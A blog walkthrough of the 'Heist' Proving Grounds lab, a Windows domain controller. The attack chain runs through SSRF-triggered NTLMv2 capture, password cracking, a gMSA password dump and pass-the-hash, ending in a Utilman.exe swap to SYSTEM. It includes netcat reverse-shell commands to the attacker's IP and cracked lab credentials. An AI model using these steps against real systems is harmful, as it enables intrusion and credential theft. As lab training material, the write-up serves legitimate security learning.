---
layout: post
title: "Offsec Proving Grounds - Heist Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-01
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, windows, ssrf, responder, ntlm, hash-cracking, active-directory, gmsa, serestoreprivilege, privesc]
img: ":2025-12-01-heist/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

# Heist — Proving Grounds

**IP:** 192.168.138.165
**OS:** Windows Server 2019 (DC01)
**Stack:** Python/Werkzeug HTTP / Active Directory / gMSA / RDP
**Vulnerability chain:** SSRF → Responder NTLMv2 capture → credential crack → gMSA password read →
SeRestorePrivilege → Utilman.exe swap → SYSTEM via RDP lock screen

______________________________________________________________________

## 1. Overview

Heist is a Windows domain controller box where every step of the attack chain feeds cleanly into the next. A Python web
app with an SSRF vulnerability forces the DC to authenticate outbound to my listener, leaking an NTLMv2 hash that cracks
to a plaintext password. That credential lands me in a group with permission to read a gMSA password — which logs me in
as a service account carrying SeRestorePrivilege. The escalation from there is a file-rename trick on Utilman.exe that
turns the RDP lock screen into a SYSTEM shell.

______________________________________________________________________

## 2. Reconnaissance

### 2.1 Port Scan

I used Rustscan to identify open ports, then passed the results through Nmap for service and version detection:

```bash
rustscan -a 192.168.138.165 --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service  | Detail                      |
| ---- | -------- | --------------------------- |
| 53   | DNS      | —                           |
| 88   | Kerberos | Windows Kerberos            |
| 389  | LDAP     | `heist.offsec`              |
| 445  | SMB      | Signing: required           |
| 3389 | RDP      | `DC01.heist.offsec`         |
| 5985 | WinRM    | —                           |
| 8080 | HTTP     | Werkzeug/1.0.1 Python/3.9.0 |

Port 8080 is immediately interesting — Werkzeug is a Python WSGI library, which means someone has written a custom web
app and is serving it directly. Custom apps on internal infrastructure often have logic vulnerabilities that
off-the-shelf software would not.

The presence of ports 88, 389, and 445 together with a hostname of `DC01.heist.offsec` confirmed this is a domain
controller, which shaped my escalation thinking from the start.

### 2.2 Web Enumeration

Navigating to `http://192.168.138.165:8080/` revealed an app called "Super Secure Web Browser" — a simple form with a
single input field. Inspecting the HTML confirmed the parameter name:

```html
<input name="url" placeholder="Enter URL"/>
```

A "Random topic" link on the page already used the `?url=` parameter pointing at `http://localhost`, demonstrating that
the app fetches arbitrary URLs server-side. This is the definition of an **SSRF** (Server-Side Request Forgery)
vulnerability — the server makes HTTP requests on behalf of a user-supplied URL with no apparent filtering.

I also checked SMB with null and guest sessions, both of which were denied. With no other exposed services, the SSRF on
port 8080 was the clear entry point.

______________________________________________________________________

## 3. Vulnerability Identification

### SSRF via `?url=` parameter

The web app fetches any URL supplied in the `url` parameter and returns the response to the browser. There is no evident
validation or allowlist. This means I can point the server at any host — including my own attack machine — which forces
the DC to initiate an outbound HTTP request from its own machine account context.

**Why this is exploitable:** Windows HTTP clients authenticate using the credentials of the process making the request.
If that process runs as a domain user (or machine account), Windows will attempt NTLM authentication when challenged.
Responder exploits this by presenting an SMB or HTTP listener that immediately demands NTLM credentials — the client
obliges, and we capture the NTLMv2 hash.

### NTLMv2 hash capture via Responder

Responder is a tool that listens on multiple protocols (SMB, HTTP, LDAP, and others) and responds to authentication
requests by demanding NTLM credentials, then logging the challenge-response hashes. Once I have the NTLMv2 hash, I can
attempt offline cracking with Hashcat.

### gMSA password readable by Web Admins group

Group Managed Service Accounts (gMSA) are AD accounts whose passwords are managed automatically by the domain
controller. The password is 256 bytes of random data, stored in the `msDS-ManagedPassword` AD attribute. The
`PrincipalsAllowedToRetrieveManagedPassword` attribute on the gMSA controls which principals can read that password. If
`enox` is a member of `Web Admins`, and `Web Admins` is on that ACL, then enox can retrieve the gMSA password —
effectively inheriting the service account's privileges.

### SeRestorePrivilege → Utilman.exe swap

`SeRestorePrivilege` grants the ability to write to any file regardless of its DACL. On Windows, the RDP lock screen has
an "Ease of Access" button that launches `C:\Windows\System32\Utilman.exe` as `NT AUTHORITY\SYSTEM` — before any user is
logged in. If I can replace `Utilman.exe` with `cmd.exe`, clicking that button opens a SYSTEM command prompt on the lock
screen.

______________________________________________________________________

## 4. Exploitation

### Step 1 — Start Responder

I started Responder on my tun0 interface to intercept any inbound authentication attempts:

```bash
sudo responder -I tun0
```

Responder binds listeners on SMB (445), HTTP (80), and several other protocols simultaneously. The `-I tun0` flag tells
it to bind on the VPN interface so traffic from the lab network routes to it correctly.

### Step 2 — Trigger SSRF to force outbound authentication

With Responder running, I sent the SSRF payload — pointing the web app at my attack machine's IP:

```bash
curl "http://192.168.138.165:8080/?url=http://192.168.45.192/"
```

**Why it works:** The Werkzeug app receives this request, constructs an HTTP GET to `http://192.168.45.192/`, and sends
it from the DC. Responder receives the connection and responds with an NTLM authentication challenge. Windows — running
as user `enox` in this process context — automatically responds with the NTLMv2 challenge-response. Responder logs the
full hash.

Responder output:

```text
[HTTP] NTLMv2 Client   : 192.168.138.165
[HTTP] NTLMv2 Username : HEIST\enox
[HTTP] NTLMv2 Hash     : enox::HEIST:7a3b9f1e4c2d8a05:...
```

### Step 3 — Crack the NTLMv2 hash

I saved the captured hash to a file and ran Hashcat against the `rockyou.txt` wordlist:

```bash
hashcat -m 5600 enox.hash /usr/share/wordlists/rockyou.txt --force
```

The `-m 5600` mode targets NTLMv2 (NetNTLMv2) hashes specifically. Hashcat recovered the password quickly:

```text
enox::HEIST:...:california
```

**Credential:** `enox` / `california`

### Step 4 — Foothold via Evil-WinRM

With valid domain credentials and WinRM open on port 5985, I logged in as `enox`:

```bash
evil-winrm -i 192.168.138.165 -u 'enox' -p 'california'
```

```text
*Evil-WinRM* PS C:\Users\enox\Documents>
```

I captured the local flag from the user's desktop:

```powershell
type C:\Users\enox\Desktop\local.txt
```

```text
e22e88ea5ec2cfb62afd62b6e90f6e08
```

______________________________________________________________________

## 5. Privilege Escalation

### 5.1 enox → svc_apache$ (gMSA password read)

After landing as `enox`, I checked group membership:

```powershell
whoami /groups
```

The output confirmed `enox` is a member of the `Web Admins` group. I then queried the domain for gMSA accounts to see
what service accounts exist and who is allowed to retrieve their passwords:

```powershell
Get-ADServiceAccount -Filter * -Properties PrincipalsAllowedToRetrieveManagedPassword
```

```text
Name                                    : svc_apache$
PrincipalsAllowedToRetrieveManagedPassword : {CN=Web Admins,CN=Users,DC=heist,DC=offsec}
```

`svc_apache$` is a gMSA, and `Web Admins` — the group `enox` belongs to — is explicitly allowed to retrieve its managed
password. This means `enox` can read the raw password blob from LDAP.

I initially attempted `ConvertFrom-ADManagedPasswordBlob` on the target, but this requires the DSInternals module which
was not installed. The cleaner path was to query from Kali using NetExec's `--gmsa` flag, which handles the blob parsing
automatically:

```bash
nxc ldap 192.168.138.165 -u 'enox' -p 'california' --gmsa
```

```text
LDAP    192.168.138.165  389   DC01  [+] GMSA Dumped
LDAP    192.168.138.165  389   DC01  Account: svc_apache$   NTLM: 1169a68c02b287c7d88ce7e512acbee7
```

**Why it works:** NetExec authenticates to LDAP as `enox`, reads the `msDS-ManagedPassword` blob for `svc_apache$`
(which `enox` is permitted to do), and derives the NTLM hash from the raw password data. I now have a valid NTLM hash
for `svc_apache$` that I can use for pass-the-hash authentication — no need to crack it.

I logged into WinRM as the service account:

```bash
evil-winrm -i 192.168.138.165 -u 'svc_apache$' -H '1169a68c02b287c7d88ce7e512acbee7'
```

### 5.2 svc_apache$ → SYSTEM (SeRestorePrivilege + Utilman swap)

The first thing I checked after landing as `svc_apache$` was the privilege set:

```powershell
whoami /priv
```

```text
Privilege Name          Description                    State
======================= ============================== =========
SeRestorePrivilege      Restore files and directories  Enabled
```

`SeRestorePrivilege` is a powerful privilege that allows writing to any file regardless of the object's DACL — it was
originally designed for backup agents that need to restore files to their original permissions. Here, it gives me an
unguarded path to overwrite system binaries.

The target is `C:\Windows\System32\Utilman.exe`. When a user clicks the "Ease of Access" button on the Windows RDP lock
screen, Windows executes Utilman.exe as `NT AUTHORITY\SYSTEM` — before any login occurs. Swapping it for `cmd.exe` turns
that button into a SYSTEM shell.

The complication was that Evil-WinRM operates under a constrained token that blocks direct file operations on System32,
even with SeRestorePrivilege declared. Several approaches failed in the Evil-WinRM context:

- `Copy-Item` to System32: Access denied
- `RtlAdjustPrivilege` via inline C#: returned error -1073741727
- Registry IFEO redirect for Utilman: Access denied

The fix was switching to a Penelope shell handler, which provides a less-restricted interactive token. I uploaded `nc.exe` to the target first, then set up Penelope as the listener and triggered a callback:

```bash
# Upload nc.exe via Evil-WinRM's upload command:
upload /path/to/nc.exe C:\Windows\Temp\nc.exe

# Start Penelope on attack machine:
python3 penelope.py 9001

# Trigger reverse shell from Evil-WinRM session:
C:\Windows\Temp\nc.exe 192.168.45.192 9001 -e cmd.exe
```

From the Penelope shell, the rename worked cleanly:

```cmd
cd C:\Windows\System32
ren Utilman.exe Utilman.old
ren cmd.exe Utilman.exe
```

**Why a rename instead of a copy:** Renaming operates on the file's directory entry without re-evaluating the DACL on
the target path the same way a write does. Combined with SeRestorePrivilege, the rename succeeded where a copy or
overwrite failed.

With `cmd.exe` now in place as `Utilman.exe`, I connected via RDP:

```bash
rdesktop 192.168.138.165
```

At the Windows lock screen, I clicked the "Ease of Access" button (bottom-left). Windows executed `Utilman.exe` — which
is now `cmd.exe` — as SYSTEM, opening a command prompt on the lock screen:

```text
Microsoft Windows [Version 10.0.17763.2029]
C:\Windows\system32>whoami
nt authority\system
```

From that SYSTEM shell, I sent a reverse shell back to Kali for a stable interactive session. `nc.exe` was already in `C:\Windows\Temp\` from the earlier upload step:

```bash
# Kali listener (started before clicking the button):
nc -nlvp 444
```

```cmd
C:\Windows\Temp\nc.exe 192.168.45.192 444 -e cmd.exe
```

______________________________________________________________________

## 6. Proof

```cmd
hostname && whoami && type C:\Users\Administrator\Desktop\proof.txt && ipconfig
```

```text
DC01
nt authority\system
c66a59f42ae9131536c04cddb729da01

Windows IP Configuration

Ethernet adapter Ethernet0:
   IPv4 Address. . . . . . . . . . . : 192.168.138.165
```

______________________________________________________________________

## 7. What I Learned

**What worked:**

- Responder + SSRF is a reliable combination whenever a server-side HTTP fetch can be pointed at an attacker-controlled
  host — the Windows NTLM auto-auth behavior does the rest. The key is having the listener up *before* triggering the
  request.
- NetExec's `--gmsa` flag handles gMSA password extraction end-to-end from Kali, which sidesteps the DSInternals
  dependency problem entirely. When a Windows-side module isn't available, always check whether the same operation can
  be done remotely from your attack box.
- The Utilman.exe swap is a clean SeRestorePrivilege abuse — no exploit, no shellcode, just a file rename and a button
  click.

**What I got stuck on:**

- SeRestorePrivilege abuse through Evil-WinRM was a dead end. The constrained token that Evil-WinRM uses blocks the
  privilege from taking effect for file operations on protected directories. Switching to Penelope (which gives a
  less-restricted shell) unblocked the rename immediately. The lesson: if a privilege is listed as enabled but
  operations keep failing, the shell itself may be the constraint — not your permissions.
- `RtlAdjustPrivilege` and IFEO registry approaches both hit access denied in the Evil-WinRM context, which cost time.
  In hindsight, the simpler file-rename approach was the right instinct — I should have tried it in a different shell
  before reaching for more complex techniques.

**Key takeaway:**

gMSA accounts are increasingly common in hardened AD environments as a "secure" alternative to service account passwords
— but if the `PrincipalsAllowedToRetrieveManagedPassword` ACL is too broad (e.g., a whole group rather than a specific
machine account), any member of that group inherits the service account's privileges. Always check what groups a
foothold user belongs to, and always check if any of those groups have gMSA read rights. The privilege chain here — user
group → gMSA read → service account → SeRestorePrivilege → SYSTEM — is four hops, but each link is a clean
misconfiguration, not a bug.

______________________________________________________________________

## 8. References

- Responder by Laurent Gaffié — NTLM relay and hash capture: <https://github.com/lgandx/Responder>
- NetExec (nxc) `--gmsa` flag — gMSA password retrieval via LDAP: <https://github.com/Pennyw0rth/NetExec>
- Microsoft gMSA documentation — `msDS-ManagedPassword` attribute and `PrincipalsAllowedToRetrieveManagedPassword`:
  <https://learn.microsoft.com/en-us/windows-server/security/group-managed-service-accounts/group-managed-service-accounts-overview>
- SeRestorePrivilege abuse — Utilman.exe accessibility bypass: commonly documented in OffSec PEN-200 privilege
  escalation modules and HackTricks Windows privilege escalation reference
- Evil-WinRM — WinRM shell for pentesting: <https://github.com/Hackplayers/evil-winrm>
- Penelope shell handler: <https://github.com/brightio/penelope>
- CWE-918: Server-Side Request Forgery (SSRF) — <https://cwe.mitre.org/data/definitions/918.html>
